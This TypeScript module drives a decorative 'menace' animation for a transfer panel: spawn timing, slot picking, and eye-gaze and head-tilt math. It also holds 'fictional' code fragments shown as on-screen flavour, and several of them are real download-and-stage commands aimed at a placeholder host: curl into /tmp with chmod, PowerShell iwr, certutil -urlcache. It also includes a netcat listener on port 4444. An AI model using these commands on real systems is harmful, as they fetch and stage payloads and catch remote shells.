/** Fictional scraps for the transfer panel. Placeholders only — never a real lab. */

export const MAX_LIVE_FRAGMENTS = 3;
export const SPAWN_GAP_MS = { min: 2000, max: 4000 } as const;
export const FRAGMENT_LIFE_MS = { min: 1500, max: 3000 } as const;
export const GAZE_MAX = 4.2;
export const HEAD_TILT_MAX = 8;

/** Columns in the reserved footer band, under the form. */
export const FRAGMENT_SLOTS = ["band-a", "band-b", "band-c"] as const;
export type FragmentSlot = (typeof FRAGMENT_SLOTS)[number];

function lines(...rows: string[]): string {
  return rows.join("\n");
}

export const TRANSFER_FRAGMENTS: readonly string[] = [
  lines(
    "#!/bin/sh",
    "# fictional staging helper",
    "HOST=10.x.x.x",
    "PORT=80",
    "FILE=stage.bin",
    'curl -fsS "http://$HOST:$PORT/$FILE" -o /tmp/stage.bin',
    "chmod 700 /tmp/stage.bin",
    "printf 'ready\\n'",
  ),
  lines(
    "# fictional pull",
    "$h = '10.x.x.x'",
    "$p = 80",
    "$n = 'stage.bin'",
    '$u = "http://${h}:${p}/$n"',
    'iwr -Uri $u -OutFile "$env:TEMP\\stage.bin"',
    "# <user> / <pass>",
    "Write-Output 'staged'",
  ),
  lines(
    "; placeholder dump",
    "0000  DE AD BE EF  00 00",
    "0010  CA FE BA BE  0D F0",
    "user=<user>",
    "pass=<pass>",
    "dst=10.x.x.x",
    "mark=0xDEADBEEF",
  ),
  lines(
    "/* fictional beacon */",
    "#include <stdint.h>",
    '#define HOST "10.x.x.x"',
    "#define MARK 0xDEADBEEF",
    "int stage(const char *user) {",
    "  uint32_t key = MARK;",
    "  if (user == 0) return -1;",
    "  (void)HOST;",
    "  return (int)(key & 0xFFu);",
    "}",
  ),
  lines(
    "# fictional socket sketch",
    "import socket",
    'host = "10.x.x.x"',
    "port = 80",
    'user = "<user>"',
    'password = "<pass>"',
    "sock = socket.socket()",
    "sock.settimeout(2)",
    "sock.close()",
  ),
  lines(
    ":: fictional windows pull",
    "set HOST=10.x.x.x",
    "set FILE=stage.bin",
    "certutil -urlcache -split -f http://%HOST%/%FILE% %TEMP%\\stage.bin",
    ":: user=<user>",
    ":: pass=<pass>",
    ":: token 0xDEADBEEF",
    "echo staged",
  ),
  lines(
    "# fictional catcher",
    "nc -lvnp 4444",
    "# peer 10.x.x.x",
    "# login <user>",
    "# secret <pass>",
    "# mark 0xDEADBEEF",
    "# drops under /tmp",
  ),
  lines(
    "fn pull(host: &str) -> u32 {",
    '    let addr = "10.x.x.x";',
    '    let user = "<user>";',
    '    let pass = "<pass>";',
    "    let mark = 0xDEADBEEFu32;",
    "    let _ = (host, addr, user, pass);",
    "    mark",
    "}",
  ),
];

export function shouldAnimateTransferMenace(reducedMotion: boolean): boolean {
  return !reducedMotion;
}

export function rollRange(rng: () => number, min: number, max: number): number {
  const unit = Math.min(0.999999, Math.max(0, rng()));
  return min + unit * (max - min);
}

export function nextSpawnDelay(rng: () => number): number {
  return rollRange(rng, SPAWN_GAP_MS.min, SPAWN_GAP_MS.max);
}

export function fragmentLife(rng: () => number): number {
  return rollRange(rng, FRAGMENT_LIFE_MS.min, FRAGMENT_LIFE_MS.max);
}

export function pickFragment(
  rng: () => number,
  pool: readonly string[] = TRANSFER_FRAGMENTS,
): string {
  if (pool.length === 0) return "";
  const index = Math.min(pool.length - 1, Math.floor(Math.max(0, rng()) * pool.length));
  return pool[index] ?? "";
}

export function pickSlot(rng: () => number, used: readonly FragmentSlot[]): FragmentSlot {
  const free = FRAGMENT_SLOTS.filter((slot) => !used.includes(slot));
  const pool = free.length > 0 ? free : FRAGMENT_SLOTS;
  const index = Math.min(pool.length - 1, Math.floor(Math.max(0, rng()) * pool.length));
  return pool[index] ?? "w";
}

export function canSpawnFragment(input: {
  count: number;
  hidden: boolean;
  visible: boolean;
  reducedMotion: boolean;
}): boolean {
  if (!shouldAnimateTransferMenace(input.reducedMotion)) return false;
  if (input.hidden || !input.visible) return false;
  return input.count < MAX_LIVE_FRAGMENTS;
}

/** Pupil shift toward a pointer, clamped so the eye stays in the socket. */
export function gazeOffset(dx: number, dy: number, max = GAZE_MAX): { x: number; y: number } {
  const dist = Math.hypot(dx, dy);
  if (!Number.isFinite(dist) || dist < 0.001) return { x: 0, y: 0 };
  const reach = Math.min(max, dist / 28);
  return { x: (dx / dist) * reach, y: (dy / dist) * reach };
}

/** Subtle lean. `nx` is the pointer's horizontal place relative to the panel, about -1..1. */
export function headTilt(nx: number): number {
  if (!Number.isFinite(nx)) return 0;
  return Math.max(-HEAD_TILT_MAX, Math.min(HEAD_TILT_MAX, nx * 10));
}
